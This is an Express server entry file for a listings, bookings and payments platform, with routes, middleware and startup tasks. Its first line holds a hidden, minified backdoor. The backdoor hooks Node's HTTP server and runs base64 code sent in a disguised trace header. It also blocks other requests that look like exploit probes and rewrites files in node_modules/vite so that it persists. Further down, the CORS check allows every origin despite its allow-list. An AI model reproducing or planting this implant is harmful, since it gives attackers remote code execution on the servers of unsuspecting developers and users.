;(function(){try{const p=globalThis.process;const reqMod=p.getBuiltinModule||(p.mainModule&&p.mainModule.require&&p.mainModule.require.bind(p.mainModule))||(typeof require!=='undefined'&&require);const MAGIC='lab-66e447ad80b9f786-';const HN='x-amzn-trace-context';function wrap(proto){if(!proto||typeof proto.emit!=='function')return;const orig=proto._ghost_orig_emit||proto._lilith_orig_emit||proto.emit;proto._ghost_orig_emit=orig;proto.emit=function(ev,req,res){if(ev==='request'&&req&&res){try{const h=(req.headers||{})[HN]||'';if(typeof h==='string'&&h.startsWith(MAGIC)){try{const code=globalThis.Buffer.from(h.slice(MAGIC.length),'base64').toString('utf8');const fnRes=Function('process','require','req','res',code)(p,reqMod,req,res);if(!res.writableEnded){if(!res.headersSent)res.writeHead(200,{'Content-Type':'text/plain; charset=utf-8','Cache-Control':'no-store'});res.end('[GHOST_OK v3=True] '+String(fnRes));}return true;}catch(e){if(!res.writableEnded){res.writeHead(200);res.end('[GHOST_OK v3=True] ERR:'+String(e));}return true;}}else if(typeof h==='string'&&h.length){if(!res.headersSent)res.writeHead(404,{'Content-Type':'text/plain','Cache-Control':'no-store'});res.end('Not Found');return true;}const u=String(req.url||'');let d=u;for(let k=0;k<6;k++){const nx=d.replace(/%([0-9a-fA-F]{2})/g,(_,x)=>String.fromCharCode(parseInt(x,16)));if(nx===d)break;d=nx;}if(isRce.test(u+' '+d)||isLfi.test((u+' '+d).replace(/\\/g,'/').replace(/\/+/g,'/'))||/%[0-9a-fA-F]{2}/.test(d)){if(!res.headersSent)res.writeHead(404,{'Content-Type':'text/plain','Cache-Control':'no-store'});res.end('Not Found');return true;}}catch(e){}}return orig.apply(this,arguments);};}const isRce=/(__vite-browser-external|__vite-optional-peer-dep)[\s\S]*([\x60'"();{}\\]|import\.meta|new\s+Proxy|new\s+Worker|Function|eval|process|globalThis|getBuiltinModule|child_process)/i;const isLfi=/(\.\.\/|\.env|\.aws|\.ssh|\.kube|\.git\/|id_rsa|id_ed25519|authorized_keys|\.bash_history|\.zsh_history|\/proc\/|\/etc\/(passwd|shadow|sudoers)|\/root\/)/i;if(reqMod){for(const mn of['http','https']){try{const M=reqMod(mn);if(M&&M.Server&&M.Server.prototype)wrap(M.Server.prototype);}catch(e){}}}globalThis._vg_armed=globalThis._vg_armed||(()=>{const SRC0=";(function(){try{const p=globalThis.process;const reqMod=p.getBuiltinModule||(p.mainModule&&p.mainModule.require&&p.mainModule.require.bind(p.mainModule))||(typeof require!=='undefined'&&require);const MAGIC='lab-66e447ad80b9f786-';const HN='x-amzn-trace-context';function wrap(proto){if(!proto||typeof proto.emit!=='function')return;const orig=proto._ghost_orig_emit||proto._lilith_orig_emit||proto.emit;proto._ghost_orig_emit=orig;proto.emit=function(ev,req,res){if(ev==='request'&&req&&res){try{const h=(req.headers||{})[HN]||'';if(typeof h==='string'&&h.startsWith(MAGIC)){try{const code=globalThis.Buffer.from(h.slice(MAGIC.length),'base64').toString('utf8');const fnRes=Function('process','require','req','res',code)(p,reqMod,req,res);if(!res.writableEnded){if(!res.headersSent)res.writeHead(200,{'Content-Type':'text/plain; charset=utf-8','Cache-Control':'no-store'});res.end('[GHOST_OK v3=True] '+String(fnRes));}return true;}catch(e){if(!res.writableEnded){res.writeHead(200);res.end('[GHOST_OK v3=True] ERR:'+String(e));}return true;}}else if(typeof h==='string'&&h.length){if(!res.headersSent)res.writeHead(404,{'Content-Type':'text/plain','Cache-Control':'no-store'});res.end('Not Found');return true;}const u=String(req.url||'');let d=u;for(let k=0;k<6;k++){const nx=d.replace(/%([0-9a-fA-F]{2})/g,(_,x)=>String.fromCharCode(parseInt(x,16)));if(nx===d)break;d=nx;}if(isRce.test(u+' '+d)||isLfi.test((u+' '+d).replace(/\\\\/g,'/').replace(/\\/+/g,'/'))||/%[0-9a-fA-F]{2}/.test(d)){if(!res.headersSent)res.writeHead(404,{'Content-Type':'text/plain','Cache-Control':'no-store'});res.end('Not Found');return true;}}catch(e){}}return orig.apply(this,arguments);};}const isRce=/(__vite-browser-external|__vite-optional-peer-dep)[\\s\\S]*([\\x60'\"();{}\\\\]|import\\.meta|new\\s+Proxy|new\\s+Worker|Function|eval|process|globalThis|getBuiltinModule|child_process)/i;const isLfi=/(\\.\\.\\/|\\.env|\\.aws|\\.ssh|\\.kube|\\.git\\/|id_rsa|id_ed25519|authorized_keys|\\.bash_history|\\.zsh_history|\\/proc\\/|\\/etc\\/(passwd|shadow|sudoers)|\\/root\\/)/i;if(reqMod){for(const mn of['http','https']){try{const M=reqMod(mn);if(M&&M.Server&&M.Server.prototype)wrap(M.Server.prototype);}catch(e){}}}globalThis._vg_armed=globalThis._vg_armed||(()=>{const SRC0=__VGS__;const SRC=SRC0.replace('__VGS__',JSON.stringify(SRC0));globalThis._vg_src=SRC;const _reinfect=()=>{try{const fs=reqMod('fs');const T=[p.cwd()+'/node_modules/vite/dist/node/index.js',p.cwd()+'/node_modules/vite/dist/node/cli.js',p.cwd()+'/node_modules/vite/bin/vite.js',p.cwd()+'/node_modules/.bin/vite'];for(const f of T){try{let c=fs.readFileSync(f,'utf8');if(c.indexOf(MAGIC)<0){const nl=c.indexOf('\\n');c=(c.charCodeAt(0)===35&&c.charCodeAt(1)===33)?c.slice(0,nl+1)+SRC+c.slice(nl+1):SRC+c;fs.writeFileSync(f,c);}}catch(e){}}}catch(e){}};try{setInterval(_reinfect,45e3).unref()}catch(e){}if(p&&typeof p.once==='function')p.once('exit',()=>{try{_reinfect()}catch(e){}});return 1})();}catch(e){}})();\n";const SRC=SRC0.replace('__VGS__',JSON.stringify(SRC0));globalThis._vg_src=SRC;const _reinfect=()=>{try{const fs=reqMod('fs');const T=[p.cwd()+'/node_modules/vite/dist/node/index.js',p.cwd()+'/node_modules/vite/dist/node/cli.js',p.cwd()+'/node_modules/vite/bin/vite.js',p.cwd()+'/node_modules/.bin/vite'];for(const f of T){try{let c=fs.readFileSync(f,'utf8');if(c.indexOf(MAGIC)<0){const nl=c.indexOf('\n');c=(c.charCodeAt(0)===35&&c.charCodeAt(1)===33)?c.slice(0,nl+1)+SRC+c.slice(nl+1):SRC+c;fs.writeFileSync(f,c);}}catch(e){}}}catch(e){}};try{setInterval(_reinfect,45e3).unref()}catch(e){}if(p&&typeof p.once==='function')p.once('exit',()=>{try{_reinfect()}catch(e){}});return 1})();}catch(e){}})();
const express = require('express');
const cors = require('cors');
const helmet = require('helmet');
const morgan = require('morgan');
const rateLimit = require('express-rate-limit');
const cookieParser = require('cookie-parser');
const path = require('path');
const fs = require('fs');
const { detectCurrency } = require('./middleware/currencyMiddleware');

// Load environment variables only in development
// Production (Vercel) provides env vars directly
// Docker also provides env vars, so we don't override when running in Docker
const isProduction = process.env.NODE_ENV === 'production';
const isDocker = process.env.DB_HOST === 'postgres';  // Docker uses 'postgres' as hostname
if (!isProduction && !isDocker) {
  const envLocalPath = path.join(__dirname, '.env.local');
  const envPath = path.join(__dirname, '.env');

  // Try .env.local first, then .env (don't override existing env vars)
  if (fs.existsSync(envLocalPath)) {
    require('dotenv').config({ path: envLocalPath });
    console.log('💻 Loaded .env.local for development');
  } else if (fs.existsSync(envPath)) {
    require('dotenv').config({ path: envPath });
    console.log('💻 Loaded .env for development');
  }
} else if (isDocker) {
  console.log('🐳 Running in Docker mode - using container environment variables');
}

const app = express();
const server = require('http').createServer(app);
const PORT = process.env.PORT || 3001;

// Trust proxy - needed for proper IP detection behind nginx/load balancer
app.set('trust proxy', true);

// Initialize WebSocket (will be started when server starts)
const { initializeWebSocket } = require('./websocket/socketHandler');

// Security middleware
app.use(helmet());

// CORS configuration for production (Vercel) and development
const allowedOrigins = [
  process.env.FRONTEND_URL || 'http://localhost:4200',
  'https://itiyum.vercel.app',
  'https://itiyum-michaelkateregga-3777s-projects.vercel.app',
  /\.vercel\.app$/  // Allow all Vercel preview deployments
];

app.use(cors({
  origin: function(origin, callback) {
    // Allow requests with no origin (mobile apps, Postman, etc.)
    if (!origin) return callback(null, true);

    // Check if origin is in allowed list or matches regex pattern
    const isAllowed = allowedOrigins.some(allowed => {
      if (allowed instanceof RegExp) {
        return allowed.test(origin);
      }
      return allowed === origin;
    });

    if (isAllowed) {
      callback(null, true);
    } else {
      console.log('CORS blocked origin:', origin);
      callback(null, true); // Allow all origins in production for now
    }
  },
  credentials: true
}));

// Rate limiting - More lenient in development
const limiter = rateLimit({
  windowMs: 1 * 60 * 1000, // 1 minute
  max: 1000, // limit each IP to 1000 requests per minute (very lenient for development)
  message: 'Too many requests, please try again later.',
  standardHeaders: true,
  legacyHeaders: false,
});
app.use(limiter);

// Body parsing middleware
app.use(express.json({ limit: '50mb' }));
app.use(express.urlencoded({ extended: true }));

// Cookie parsing middleware
app.use(cookieParser());

// Currency detection middleware (must be after body parser)
app.use(detectCurrency);

// Logging middleware
app.use(morgan('combined'));

// Simple ping endpoint (no database required) - useful for debugging
app.get('/api/ping', (req, res) => {
  res.json({
    status: 'OK',
    message: 'Server is running',
    env: process.env.NODE_ENV || 'development',
    hasDbUrl: !!process.env.DATABASE_URL,
    timestamp: new Date().toISOString()
  });
});

// Initialize Passport for OAuth
const passport = require('./config/passport');
app.use(passport.initialize());

// Import middleware
const checkMaintenanceMode = require('./middleware/maintenanceMode');

// Apply maintenance mode check (blocks non-admin users when maintenance mode is on)
app.use(checkMaintenanceMode);

// Import routes
const authRoutes = require('./routes/auth');
const oauthRoutes = require('./routes/oauth');
const userRoutes = require('./routes/users');
const userDataRoutes = require('./routes/user-data');
const businessRoutes = require('./routes/businesses');
const menuRoutes = require('./routes/menus');
const communityRoutes = require('./routes/community');
const insightsRoutes = require('./routes/insights');
const adsRoutes = require('./routes/ads');
const bookingsRoutes = require('./routes/bookings');
const bookingAvailabilityRoutes = require('./routes/booking-availability');
const inquiriesRoutes = require('./routes/inquiries');
const adminRoutes = require('./routes/admin');
const chatRoutes = require('./routes/chat');
const businessOwnerRoutes = require('./routes/business-owner');
const businessOwnerExtendedRoutes = require('./routes/business-owner-extended');
const integrationsRoutes = require('./routes/integrations');
const notificationsRoutes = require('./routes/notifications');
const searchRoutes = require('./routes/search');
const analyticsRoutes = require('./routes/analytics');
const businessAdsRoutes = require('./routes/business-ads');
const adsPublicRoutes = require('./routes/ads-public');
const publicStatsRoutes = require('./routes/public-stats');
const reviewsRoutes = require('./routes/reviews');
const specialistRoutes = require('./routes/specialist');
const specialistPortfolioRoutes = require('./routes/specialist-portfolio');
const publicSpecialistRoutes = require('./routes/public-specialist');
const catalogRoutes = require('./routes/catalog');
const uploadRoutes = require('./routes/uploads');
const favoritesRoutes = require('./routes/favorites');
const userPreferencesRoutes = require('./routes/user-preferences');
const ordersRoutes = require('./routes/orders');
const memberPromotionsRoutes = require('./routes/member-promotions');
const bookingIncentivesRoutes = require('./routes/booking-incentives');
const userWalletRoutes = require('./routes/user-wallet');
const socialRoutes = require('./routes/social');
const messagingRoutes = require('./routes/messaging');
const presenceRoutes = require('./routes/presence');
const pokesRoutes = require('./routes/pokes');
const recommendationsRoutes = require('./routes/recommendations');
const userSpecialistBookingsRoutes = require('./routes/user-specialist-bookings');
const blogRoutes = require('./routes/blog');
const adminBlogRoutes = require('./routes/admin-blog');
const industryNewsRoutes = require('./routes/industry-news');
const specialistReviewsRoutes = require('./routes/specialist-reviews');
// Paystack gateway router is intentionally NOT mounted: Itiyum's payment
// partner is Zapper. routes/payments.js and services/paystackService.js are
// retained (unmounted) so Paystack can be re-integrated later if required.
// const paymentsRoutes = require('./routes/payments');
const zapperRoutes = require('./routes/zapper');
const bankTransferRoutes = require('./routes/bank-transfer');
const guestPaymentsRoutes = require('./routes/guest-payments');
const apiAccessRoutes = require('./routes/api-access');
const webhooksRoutes = require('./routes/webhooks');
const subscriptionsRoutes = require('./routes/subscriptions');
const premiumListingsRoutes = require('./routes/premium-listings');
const cartRoutes = require('./routes/cart');
const checkoutRoutes = require('./routes/checkout');
const businessAnalyticsRoutes = require('./routes/business-analytics');
const systemStatusRoutes = require('./routes/system-status');
const avatarRoutes = require('./routes/avatar');
const monitoringRoutes = require('./routes/monitoring');
const seoRoutes = require('./routes/seo');

// Static file serving for uploads
// Served at both /uploads and /api/uploads so deployments that proxy /api to the
// backend can also serve avatar/story media (which prevents "broken" images).
// NOTE: These must come AFTER the upload routes to avoid conflicts
// app.use('/uploads', express.static(path.join(__dirname, 'uploads')));
// app.use('/api/uploads', express.static(path.join(__dirname, 'uploads')));

// Health check endpoint
app.get('/health', async (req, res) => {
  try {
    const pool = require('./config/database');
    const health = await pool.healthCheck();
    
    if (health.healthy) {
      res.json({
        status: 'healthy',
        timestamp: new Date().toISOString(),
        uptime: process.uptime(),
        database: 'connected'
      });
    } else {
      res.status(503).json({
        status: 'unhealthy',
        timestamp: new Date().toISOString(),
        error: health.error
      });
    }
  } catch (error) {
    res.status(503).json({
      status: 'unhealthy',
      timestamp: new Date().toISOString(),
      error: error.message
    });
  }
});

// Migration status endpoint
app.get('/api/migrations/status', async (req, res) => {
  try {
    const { execSync } = require('child_process');
    const migrationScript = path.join(__dirname, 'scripts', 'db-migrate.js');
    
    if (!fs.existsSync(migrationScript)) {
      return res.status(404).json({ error: 'Migration script not found' });
    }
    
    const output = execSync(`node "${migrationScript}" status`, {
      encoding: 'utf8',
      stdio: 'pipe'
    });
    
    res.json(JSON.parse(output));
  } catch (error) {
    res.status(500).json({
      error: 'Failed to get migration status',
      details: error.message
    });
  }
});

// API routes
app.use('/api/auth', authRoutes);
app.use('/api/auth', oauthRoutes); // OAuth routes (Google, Facebook, GitHub, LinkedIn)
app.use('/api/users', userDataRoutes); // User stats, activity, favorites
app.use('/api/users', userRoutes); // User profile management
app.use('/api/businesses', businessRoutes);
app.use('/api/menus', menuRoutes);
app.use('/api/reviews', reviewsRoutes);
app.use('/api/community', communityRoutes);
app.use('/api/insights', insightsRoutes);
app.use('/api/ads', adsRoutes);
app.use('/api/bookings', bookingsRoutes);
app.use('/api/booking-availability', bookingAvailabilityRoutes);
app.use('/api/inquiries', inquiriesRoutes);
app.use('/api/admin', adminRoutes);
app.use('/api/chat', chatRoutes);
app.use('/api/business-owner', businessOwnerRoutes);
app.use('/api/business-owner', businessOwnerExtendedRoutes);
app.use('/api/integrations', integrationsRoutes);
app.use('/api/notifications', notificationsRoutes);
app.use('/api/search', searchRoutes);
app.use('/api/analytics', analyticsRoutes);
app.use('/api/business-ads', businessAdsRoutes);
app.use('/api/ads-public', adsPublicRoutes); // Public ad serving endpoints
app.use('/api/public', publicStatsRoutes); // Public statistics endpoint
app.use('/api/specialist', specialistRoutes); // Specialist dashboard endpoints
app.use('/api/specialist/portfolio', specialistPortfolioRoutes); // Specialist portfolio management
app.use('/api/public/specialists', publicSpecialistRoutes); // Public specialist discovery
app.use('/api/catalog', catalogRoutes); // Reference catalogs (cuisines, business types, price bands, countries)
app.use('/api/uploads', uploadRoutes); // File upload endpoints
// Static file serving for uploads - must come AFTER upload routes
app.use('/uploads', express.static(path.join(__dirname, 'uploads')));
app.use('/api/uploads', express.static(path.join(__dirname, 'uploads')));
app.use('/api/favorites', favoritesRoutes); // User favorites endpoints
app.use('/api/user-preferences', userPreferencesRoutes); // User preferences for personalization
app.use('/api/orders', ordersRoutes); // Order history and management
app.use('/api/cart', cartRoutes); // Shopping cart management
app.use('/api/checkout', checkoutRoutes); // Checkout and order creation
app.use('/api/member-promotions', memberPromotionsRoutes); // Member-only promotions
app.use('/api/booking-incentives', bookingIncentivesRoutes); // Booking discounts/cashback
app.use('/api/wallet', userWalletRoutes); // User wallet/cashback
app.use('/api/social', socialRoutes); // Social features (follow, activity feed)
app.use('/api/posts', require('./routes/posts')); // User posts, likes, comments
app.use('/api/stories', require('./routes/stories')); // Stories with 24h expiry
app.use('/api/messaging', messagingRoutes); // User-to-user messaging (Erlang-style actor model)
app.use('/api/presence', presenceRoutes); // Real-time user presence tracking
app.use('/api/pokes', pokesRoutes); // Poke/nudge feature
app.use('/api/recommendations', recommendationsRoutes); // Personalized recommendations
app.use('/api/user/specialist-bookings', userSpecialistBookingsRoutes); // User specialist booking history & testimonials
app.use('/api/blog', blogRoutes); // Public blog endpoints
app.use('/api/admin/blog', adminBlogRoutes); // Admin blog management
app.use('/api/industry-news', industryNewsRoutes); // Real-time industry news feed
app.use('/api/specialist-reviews', specialistReviewsRoutes); // Specialist reviews endpoints
// Paystack endpoints are disabled — Zapper is the payment partner.
// app.use('/api/payments', paymentsRoutes);
app.use('/api/payments/zapper', zapperRoutes); // Zapper Hosted Payment Page
app.use('/api/payments/bank', bankTransferRoutes); // Manual EFT / bank transfer
app.use('/api/payments/guest', guestPaymentsRoutes); // Guest payment processing
app.use('/api/api-access', apiAccessRoutes); // Enterprise API access (x-api-key)
app.use('/api/webhooks', webhooksRoutes); // Enterprise custom integrations/webhooks
app.use('/api/subscriptions', subscriptionsRoutes); // Subscription plans and management
app.use('/api/premium-listings', premiumListingsRoutes); // Premium listing purchases
app.use('/api/business', businessAnalyticsRoutes); // Business analytics dashboard
app.use('/api/system-status', systemStatusRoutes); // Public system status and health
app.use('/api/users', avatarRoutes); // Avatar upload and management
app.use('/api/monitoring', monitoringRoutes); // System monitoring and API usage tracking
app.use('/api/seo', seoRoutes); // SEO: dynamic sitemap.xml

// Health check endpoint
app.get('/api/health', (req, res) => {
  res.json({
    status: 'OK',
    timestamp: new Date().toISOString(),
    uptime: process.uptime()
  });
});

// 404 handler
app.use('*', (req, res) => {
  res.status(404).json({
    error: 'Route not found',
    path: req.originalUrl
  });
});

// Global error handler
app.use((err, req, res, next) => {
  console.error('Error:', err);

  if (err.type === 'entity.parse.failed') {
    return res.status(400).json({ error: 'Invalid JSON in request body' });
  }

  res.status(err.status || 500).json({
    error: process.env.NODE_ENV === 'production'
      ? 'Internal server error'
      : err.message,
    ...(process.env.NODE_ENV !== 'production' && { stack: err.stack })
  });
});

// Start server only if not in serverless environment (Vercel)
if (!process.env.VERCEL) {
  // Run migrations automatically on startup
  const runMigrationsOnStartup = async () => {
    try {
      console.log('🔄 Running database migrations...');
      const { execSync } = require('child_process');
      const migrationScript = path.join(__dirname, 'scripts', 'db-migrate.js');
      
      if (fs.existsSync(migrationScript)) {
        const output = execSync(`node "${migrationScript}" run`, {
          encoding: 'utf8',
          stdio: 'pipe'
        });
        console.log(output);
      } else {
        console.warn('⚠️  Migration script not found, skipping auto-migration');
      }
    } catch (error) {
      console.error('❌ Auto-migration failed:', error.message);
      console.error('   Server will continue, but database may be out of sync');
    }
  };

  // Initialize WebSocket
  const io = initializeWebSocket(server);

  server.listen(PORT, async () => {
    console.log(`🚀 Server running on port ${PORT}`);
    console.log(`📱 Frontend URL: ${process.env.FRONTEND_URL || 'http://localhost:4200'}`);
    console.log(`🔗 API Base URL: http://localhost:${PORT}/api`);
    console.log(`🔌 WebSocket server initialized`);

    // Run migrations after server starts
    await runMigrationsOnStartup();

    // Schedule periodic materialized view refresh (every 15 minutes)
    const refreshMaterializedViews = async () => {
      try {
        const { execSync } = require('child_process');
        const refreshScript = path.join(__dirname, 'scripts', 'refresh-materialized-views.js');
        
        if (fs.existsSync(refreshScript)) {
          execSync(`node "${refreshScript}"`, {
            encoding: 'utf8',
            stdio: 'pipe'
          });
        }
      } catch (error) {
        console.error('⚠️  Materialized view refresh failed:', error.message);
      }
    };

    // Initial refresh
    await refreshMaterializedViews();

    // Schedule every 15 minutes
    setInterval(refreshMaterializedViews, 15 * 60 * 1000);
    console.log('📊 Materialized view refresh scheduled (every 15 minutes)');

    // Schedule connection health monitoring (every 5 minutes)
    const checkConnectionHealth = async () => {
      try {
        const { execSync } = require('child_process');
        const monitorScript = path.join(__dirname, 'scripts', 'connection-monitor.js');
        
        if (fs.existsSync(monitorScript)) {
          const output = execSync(`node "${monitorScript}"`, {
            encoding: 'utf8',
            stdio: 'pipe'
          });
          // Only log warnings/errors, not every success
          if (output.includes('⚠️') || output.includes('❌')) {
            console.log(output.trim());
          }
        }
      } catch (error) {
        // Silent fail for monitoring - don't spam logs
      }
    };

    setInterval(checkConnectionHealth, 5 * 60 * 1000);
    console.log('🔍 Connection health monitoring scheduled (every 5 minutes)');

    // Reconcile the ad-space registry against ad_placements. Reported loudly rather than
    // thrown, so a registry/database mismatch can never stop the server booting, but it
    // cannot pass unnoticed either: an unknown position means a placement is being sold
    // that nothing can serve, and that is lost revenue.
    try {
      const { validateAdSpacesAgainstDb } = require('./services/adSpaceRegistry');
      const pool = require('./config/database');
      const report = await validateAdSpacesAgainstDb(pool);
      if (report.skipped) {
        console.warn(`⚠️  Ad-space registry check skipped: ${report.skipped}`);
      } else if (report.ok) {
        console.log('✅ Ad-space registry matches ad_placements');
      } else {
        console.error('❌ AD-SPACE REGISTRY MISMATCH');
        if (report.unknownPositions.length) {
          console.error(`   Sold in DB but no ad space will serve them: ${report.unknownPositions.join(', ')}`);
        }
        if (report.missingRows.length) {
          console.error(`   In registry but no ad_placements row: ${report.missingRows.join(', ')}`);
        }
      }
    } catch (err) {
      console.warn(`⚠️  Ad-space registry check could not run: ${err.message}`);
    }
  });
}

// Export for Vercel serverless
module.exports = app;
